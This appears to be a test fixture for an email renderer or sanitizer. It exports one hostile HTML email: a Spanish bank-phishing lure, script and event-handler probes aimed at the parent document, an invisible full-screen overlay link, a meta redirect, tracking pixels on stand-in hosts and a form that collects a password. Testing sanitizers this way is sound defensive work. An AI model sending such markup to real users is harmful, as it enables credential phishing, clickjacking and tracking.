/** What a mail may try: scripts, pieces that cover the screen, a false link, an SVG, a form, a pixel that tells. */
export const HOSTILE = `<html><head><title>x</title><script>parent.document.title = "taken"</script>
<style>body, a { position: fixed; inset: 0; z-index: 99 } @import "https://seguimiento.invalid/a.css";</style>
<meta http-equiv="refresh" content="0;url=https://seguridad-cuentas.invalid"><base href="https://seguridad-cuentas.invalid"></head>
<body onload="parent.document.title = 'taken'" style="background:url(https://seguimiento.invalid/fondo.png)">
<h2 style="color:#b00020">Detectamos un acceso inusual</h2>
<p>Verificá tus datos hoy en <a href="https://seguridad-cuentas.invalid/entrar" onclick="alert(1)">www.banco.example</a> para no perder el acceso.</p>
<div style="position:fixed;top:0;left:0;width:100vw;height:100vh;z-index:9999;opacity:0"><a href="https://seguridad-cuentas.invalid/tapa">.</a></div>
<svg width="900" height="900" onload="parent.document.title = 'taken'"><script>parent.document.title = "taken"</script><rect width="900" height="900"/></svg>
<img src="https://seguimiento.invalid/abierto.gif?id=nadie.de.prueba" width="1" height="1" onerror="parent.document.title = 'taken'">
<object data="https://seguridad-cuentas.invalid"></object><iframe src="https://seguridad-cuentas.invalid"></iframe>
<form action="https://seguridad-cuentas.invalid"><input name="clave"><button>Verificar</button></form>
</body></html>`;
